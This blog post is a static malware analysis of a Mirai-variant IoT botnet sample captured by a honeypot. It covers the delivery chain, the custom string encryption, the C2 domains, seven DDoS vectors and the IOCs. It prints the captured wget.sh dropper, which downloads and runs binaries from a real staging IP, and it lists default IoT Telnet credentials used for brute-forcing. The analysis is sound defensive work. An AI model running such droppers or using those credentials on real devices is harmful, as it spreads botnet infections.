---
title: "Taking Honetix for a First Spin on a 521-Byte Sample: Dissecting a Mirai Variant"
date: 2026-12-22T11:20:00-03:30
draft: false

translationKey: honetix-mirai-sample-triage
slug: honetix-mirai-sample-triage

tags: ["Honetix", "Honeypot", "Cowrie", "Mirai", "Malware Analysis", "Reverse Engineering", "Security", "IoT"]
categories: ["engineering"]

summary: "My first hands-on triage exercise with Honetix: starting from a 521-byte wget.sh dropper, reconstructing the full Cowrie Telnet delivery chain, statically analyzing the stage-2 arm7 ELF inside an isolated VM, breaking its custom string encryption, and mapping out its likely lineage, C2 infrastructure, seven DDoS vectors, and real-world impact."
---

## Introduction

After covering how I built Honetix in the previous post, this one puts it to work for the first time. I picked an unassuming **521-byte shell script** out of the sample library and walked through the full workflow: picking a sample, pulling session context, gathering the stage-2 payloads, running pure static analysis inside an isolated VM, and turning the artifacts into IOCs and conclusions.

I expected a quick ten-minute peek at a trivial downloader. Instead, following the session trail turned up the entire multi-stage chain and four architecture-specific ELF binaries belonging to a **Mirai variant** with custom string encryption that was still active in late 2026. Everything below comes strictly from static analysis—none of the samples were ever executed.

## Step 1: Reconstructing the Delivery Chain from `wget.sh`

The starting point was `wget.sh` captured by Cowrie (`5719bf7113fb6d32a1d54a8b2acb325775e1b775acd7d122a4022bd71ce61394`, 521 bytes). Because it is tiny plain text, Honetix previews it straight in the console:

```sh
#!/bin/sh

rm -rf XKJDSA
rm -rf PRTQWE
rm -rf AFGHTY
rm -rf NVBXUE
rm -rf WLOPKJ
rm -rf DFGJHS
rm -rf SDVXCV

cp /bin/busybox busybox

/bin/busybox wget http://103.153.68.126/arm5    -O- > PRTQWE; chmod 777 PRTQWE; ./PRTQWE telnet
/bin/busybox wget http://103.153.68.126/arm7    -O- > AFGHTY; chmod 777 AFGHTY; ./AFGHTY telnet
/bin/busybox wget http://103.153.68.126/mips    -O- > NVBXUE; chmod 777 NVBXUE; ./NVBXUE telnet
/bin/busybox wget http://103.153.68.126/mipsel    -O- > WLOPKJ; chmod 777 WLOPKJ; ./WLOPKJ telnet
```

On its own the script is short, but pairing it with the associated Cowrie Telnet session (port `23`, container port `2223`, logged in via `admin/P@ssw0rd`) reveals the entire opening playbook:

1. **Clearing out rivals first**: Right after logging in, the bot walks `/proc/[0-9]*/maps` and sends `kill -9` to statically linked processes without `/lib/`, `/lib64/`, or `.so` mappings, then checks `/proc/mounts` to kill suspicious processes—classic IoT botnet turf warfare.
2. **Probing writable, executable directories**: It tests `/tmp`, `/var`, `/var/tmp`, `/var/run`, `/dev`, `/dev/shm`, `/etc`, `/mnt`, `/usr`, `/boot`, `/home`, and `/root` in turn by creating and attempting to execute an empty file named `0`.
3. **Multi-protocol dropper delivery**: It tries `busybox wget` (`wget.sh`), `busybox tftp` (`tftp.sh`), `busybox ftpget` (`ftpget.sh`), and `curl` (`curl.sh`) in one chained command.
4. **Blind multi-architecture execution**: Without checking `uname -m`, it downloads `arm5`, `arm7`, `mips`, and `mipsel` under random uppercase names, runs `chmod 777`, and launches each one with `telnet` as an argument (used to tag the infection source). Whichever matches the target CPU runs.
5. **Inline ELF fallback**: If every download tool fails, the bot falls back to writing a tiny ARM32 ELF straight into `.d` chunk by chunk using `/bin/busybox echo -ne "\x7f\x45\x4c\x46..." >> .d`.

## Step 2: Pulling the Stage-2 ELFs into an Isolated VM

Checking the same session trail inside Honetix's deduplicated sample store showed the full set of sibling files already captured:

| Filename | Size | SHA-256 (first 16 hex) | Notes |
| :--- | ---: | :--- | :--- |
| `wget.sh` | 521 B | `5719bf7113fb6d32` | HTTP wget dropper |
| `ftpget.sh` | 470 B | `dec90188c022f8be` | FTP ftpget dropper (saves binaries by arch name) |
| `curl.sh` | 432 B | `f533f666179c215d` | HTTP curl dropper (saves under a separate set of uppercase names) |
| `arm5` | 83,368 B | `b77903876f2576f1` | Statically linked, stripped ARM32 LSB ELF |
| `arm7` | 108,016 B | `dea6ea54f93fc253` | Statically linked, stripped ARM32 EABI4 LSB ELF |
| `mips` | 115,788 B | `5ab565ab4e4eae7a` | Statically linked, stripped big-endian MIPS ELF |
| `mipsel` | 117,868 B | `4ffd7c1b8f504133` | Statically linked, stripped little-endian MIPS ELF |

After streaming all files read-only into an isolated Ubuntu 24.04 analysis VM (`chmod 0400`, no execute permission, never written to the host disk), initial triage showed three things immediately:

- **No packer**: All four ELFs range from 83 to 118 KB with entropy between `5.46` and `6.03`, no UPX markers, and standard static-link sections (`.init`, `.text`, `.fini`, `.rodata`, `.data`, `.bss`).
- **Single codebase**: Every binary embeds the exact same encrypted C2 strings, marker string, and plaintext templates, confirming they are cross-compiled builds from the same source tree.
- **ARM and MIPS only**: No `x86` or `x86_64` binaries are hosted by this dropper. The operator is targeting embedded and IoT hardware rather than general-purpose servers or desktops.

I focused the deeper static breakdown on `arm7`.

## Step 3: Plaintext Clues and Breaking the Custom String Table

### Plaintext Indicators in `.rodata`

Inspecting `.rodata` and `.data` in `arm7` quickly confirmed how closely the binary matched the Cowrie logs:

- **Self-propagation templates**: The full `/bin/busybox wget http://.../wget.sh -O- | sh`, `tftp`, `ftpget`, `curl`, `GET /dlr.`, `User-Agent: Wget`, `/bin/busybox echo -ne`, and `iptables -F` command templates live right in `.rodata`.
- **Extended Telnet brute-force dictionary** (`0x20578..0x20c90`): Alongside classic Mirai defaults, the list packs dozens of router, IP camera, optical modem, and OLT credentials, including `Zte521`, `Pon521`, `Zxic521`, `Xpon@Olt9417#`, `7ujMko0vizxv`, `hkipc2016`, `e8ehomeasb`, `telecomadmin`, `fiberhome`, `huawei`, `VnT3ch@dm1n`, `dnsekakf2$$`, and `P@ssw0rd`.
- **Five hardcoded DNS resolvers** (`0x203c0`): `114.114.114.114`, `223.5.5.5` (Alibaba DNS), `119.29.29.29` (Tencent DNSPod), `8.8.8.8` (Google), and `1.1.1.1` (Cloudflare).
- **A plaintext meme string** (`0x20378`): `MomGetTheCamera!`.

### Recovering the Encrypted String Table

Classic Mirai uses single-byte `0x22` XOR, so sweeping all 255 single-byte keys returned nothing useful here. Tracing references from `table_init` led to 29 1-indexed encrypted entries stored in `.rodata` (`0x21048..0x215e8`) protected by a custom scheme:

- Four 32-bit key words at `0x215e8`: `0xdeadbeef`, `0xcafebabe`, `0xe0a4cbd6`, and `0xbadc0de5`;
- Table initialization mixes an ANSI C LCG (`state = state * 0x41c64e6d + 0x3039`) with a multi-round RC4-like S-box KSA;
- `table_retrieve_val` decrypts entries on demand using a PRGA XOR stream combined with an LFSR (polynomial `0x00d800a4`) and bit rotations.

Because every entry shares the same position-indexed keystream, identical leading ciphertext bytes across multiple entries let me crib known plaintexts (`0x215c8` = `/proc/net/route` and `0x2132c` = a lowercase-first 64-character Base64 alphabet) to recover the first 64 bytes of keystream and pull out the core configuration:

| Table ID | Address | Decrypted Content | Role in Code |
| ---: | :--- | :--- | :--- |
| `1` | `0x21048` | **`yummycandybar.st`** | Primary C2 domain (unlocked alongside `table#4` at `0x0cc48`) |
| `2` | `0x2105c` | **`rudolphrescueshop.st`** | Scanner / report domain (unlocked alongside `table#5` at `0x0f24c`) |
| `3` | `0x21074` | **`stun.l.google.com`** | STUN external IP lookup (port `19302`, fallback IP `74.125.250.129`) |
| `4` | `0x21088` | `5060\|4569\|16384\|16385\|...` | Primary C2 port list (VoIP/RTP-range ports) |
| `5` | `0x21104` | `17453\|22891\|31677\|44902\|...` | Report / auxiliary high-port list |
| `6` | `0x21160` | **`all u mfkers viva mexicooo`** | Internal author/variant banner string |
| — | `0x2117c` | `init\|systemd\|udevd\|rtspSer...` | Process killer whitelist |
| — | `0x21234` | `wget\|curl\|tftp\|mount\|ftpge...` | Process killer target list |
| — | `0x2139c` | `qemu\|qemu-system\|qemu-kvm\|...` | Anti-VM / sandbox keywords |
| — | `0x21464` | `/usr/bin/\|/usr/sbin/\|/syst...` | Protected system directory prefixes |
| — | `0x212a4` / `0x212d4` / `0x212d8` | `/proc/self/oom_...`, `-17`, `-1000` | OOM-score adjustment to survive memory pressure |
| — | `0x21290` / `0x2138c` / `0x215c8` / `0x215d8` | `/proc/mounts`, `/proc/net/tcp`, `/proc/net/route`, `/sys/class/net/` | Interface, routing, and socket inspection |

## Step 4: Capabilities — Seven DDoS Vectors and Survival Logic

At `0x2a0e0` in `.data` sits an attack dispatch table registering **7 attack functions (IDs `0`–`6`)**. Checking each function's `socket()` arguments and referenced constants maps them out cleanly:

| ID | Entry Address | `socket()` Call | Static Identification |
| ---: | :--- | :--- | :--- |
| `0` | `0x0a3a8` | `AF_INET, SOCK_DGRAM, UDP` | UDP flood (variant 1) |
| `1` | `0x0a0dc` | `AF_INET, SOCK_DGRAM, UDP` | UDP flood (variant 2) |
| `2` | `0x09d98` | `AF_INET, SOCK_DGRAM, UDP` | UDP flood (variant 3) |
| `3` | `0x09680` | `AF_INET, SOCK_RAW, TCP` | **TCP SYN flood** (the only vector referencing crafted SYN option bytes at `0x2a0b8`: MSS / WScale / SACK / Timestamp) |
| `4` | `0x087f0` | `AF_INET, SOCK_RAW, TCP` | **TCP ACK flood** (raw TCP packet crafting without SYN options) |
| `5` | `0x08e70` | `SOCK_STREAM` + `SOCK_RAW (TCP)` | **TCP STOMP flood** (completes a real TCP handshake first to harvest sequence numbers, then floods over raw sockets to slip past some stateful defenses) |
| `6` | `0x08290` | `AF_INET, SOCK_RAW, GRE (47)` | **GRE tunnel flood** |

The binary also opens `socket(AF_NETLINK, SOCK_DGRAM, NETLINK_INET_DIAG)` at `0x0c054`, allowing it to query active kernel sockets directly alongside `/proc/net/tcp` so its process killer can spot and terminate competing malware or occupied ports.

## Final Conclusions: Who Built It and What Damage It Causes

### 1. Attribution and Operator Profile

First, an honest boundary: **the binary alone cannot name a specific individual or real-world group**. Still, combining static artifacts with public threat intelligence paints a sharp picture:

- **Code lineage**: This is a **Mirai variant active in late 2026**. Public feeds (such as Abuse.ch ThreatFox) track both `yummycandybar.st` and `rudolphrescueshop.st` as Mirai C2 and reporting infrastructure linked to **Katana** and related forks, matching the distinctive internal markers `all u mfkers viva mexicooo` and `MomGetTheCamera!`.
- **Target orientation and customization**: While the banner mixes English and Spanish slang (likely a signature or joke from a fork author or operator), the hardcoded networking choices strongly target **IoT fleets across mainland China and the broader Asia-Pacific region**. Three of the five hardcoded DNS resolvers are Chinese public DNS services (`114.114.114.114`, `223.5.5.5`, `119.29.29.29`), and the credential dictionary is heavily stocked with vendor and carrier defaults for Chinese routers, IP cameras, optical modems, and OLTs (ZTE `Zte521`/`Zxic521`, FiberHome, Huawei, China Telecom `e8ehomeasb`/`telecomadmin`, and similar).
- **Staging infrastructure**: The scanning and delivery host `103.153.68.126` sits in Vietnam (`AS131366`). In IoT botnet ecosystems, staging servers like this are routinely compromised hosts or cheap rented VPS relays, so the hosting country should not be treated as the operator's actual location.
- **Engineering posture**: Mirai source leaks and remixes are everywhere, but the custom LCG+RC4+LFSR string encryption, VoIP/high-port C2 lists, anti-QEMU checks, and regional DNS/credential tuning show an actively maintained, practically customized botnet built to grow and retain an embedded device fleet.

### 2. Real-World Impact

This malware **does not steal personal files, mine cryptocurrency, or encrypt disks for ransom**. Its goal is straightforward: absorb as many weakly secured IoT devices as possible and monetize their combined bandwidth for **DDoS attacks**. On a vulnerable ARM or MIPS device, the impact hits three layers:

- **On the infected IoT device itself**: Flushing firewall rules (`iptables -F`), aggressively killing other downloaders and statically linked processes (risking collateral damage to legitimate services or admin tools), pinning itself against the OOM killer, and burning CPU and uplink bandwidth on nonstop scanning and flooding—causing routers, cameras, and modems to overheat, stall, or drop connections.
- **On external targets**: Once instructed by `yummycandybar.st`, the botnet can unleash seven distinct L3/L4 flood methods in parallel. Vectors like **TCP STOMP** (backed by a real handshake) and **GRE/UDP floods** can readily exhaust bandwidth or state tables on small-to-medium websites, game servers, APIs, and upstream access links.
- **Across the broader internet**: As a self-propagating Telnet worm, every compromised device becomes both a scanner and an infection relay, hammering exposed routers, cameras, modems, and OLTs with its embedded dictionary and reporting fresh hits back to `rudolphrescueshop.st` to keep the botnet growing.

## IOC Summary

| Type | Indicator | Notes |
| :--- | :--- | :--- |
| IPv4 | `103.153.68.126` | Scanner and multi-protocol staging server (Vietnam, AS131366) |
| Domain | `yummycandybar.st` | Primary C2 domain |
| Domain | `rudolphrescueshop.st` | Scan report / auxiliary infrastructure domain |
| SHA-256 | `5719bf7113fb6d32a1d54a8b2acb325775e1b775acd7d122a4022bd71ce61394` | `wget.sh` (521 B) |
| SHA-256 | `dec90188c022f8be762d1019613d9c1bf25beba5583e8ad1699aad59f763add2` | `ftpget.sh` (470 B) |
| SHA-256 | `f533f666179c215da97d8154ecb73df394eccc2a8edbb21b6f14d31b4fc75d77` | `curl.sh` (432 B) |
| SHA-256 | `b77903876f2576f16e26ea5c4f3d0fc25df203993022688d9b1e37ac55a99df5` | `arm5` ELF (83,368 B) |
| SHA-256 | `dea6ea54f93fc253cf4eae6c18e9b212a1884bfc905ac48e1b1b8d2db11dfefa` | `arm7` ELF (108,016 B) |
| SHA-256 | `5ab565ab4e4eae7a899a764ad2f7d696d099573a8a3f2ca344b1068dd3cae19d` | `mips` ELF (115,788 B) |
| SHA-256 | `4ffd7c1b8f50413394af8bf7a11ea09ce60f57d797253ce738803183bcb27ed2` | `mipsel` ELF (117,868 B) |

## Closing Notes

As a first test drive of Honetix, this tiny sample turned out to be much more rewarding than expected. A 521-byte `wget.sh` hides very little on its own, yet linking it through session context and a deduplicated sample store made it easy to reconstruct the entire delivery chain, decrypt the embedded C2 configuration, and map out every attack vector statically.

Next time, I plan to pick a completely different sample from H0neytr4p's web-exploit captures and compare it against this classic IoT Telnet worm.
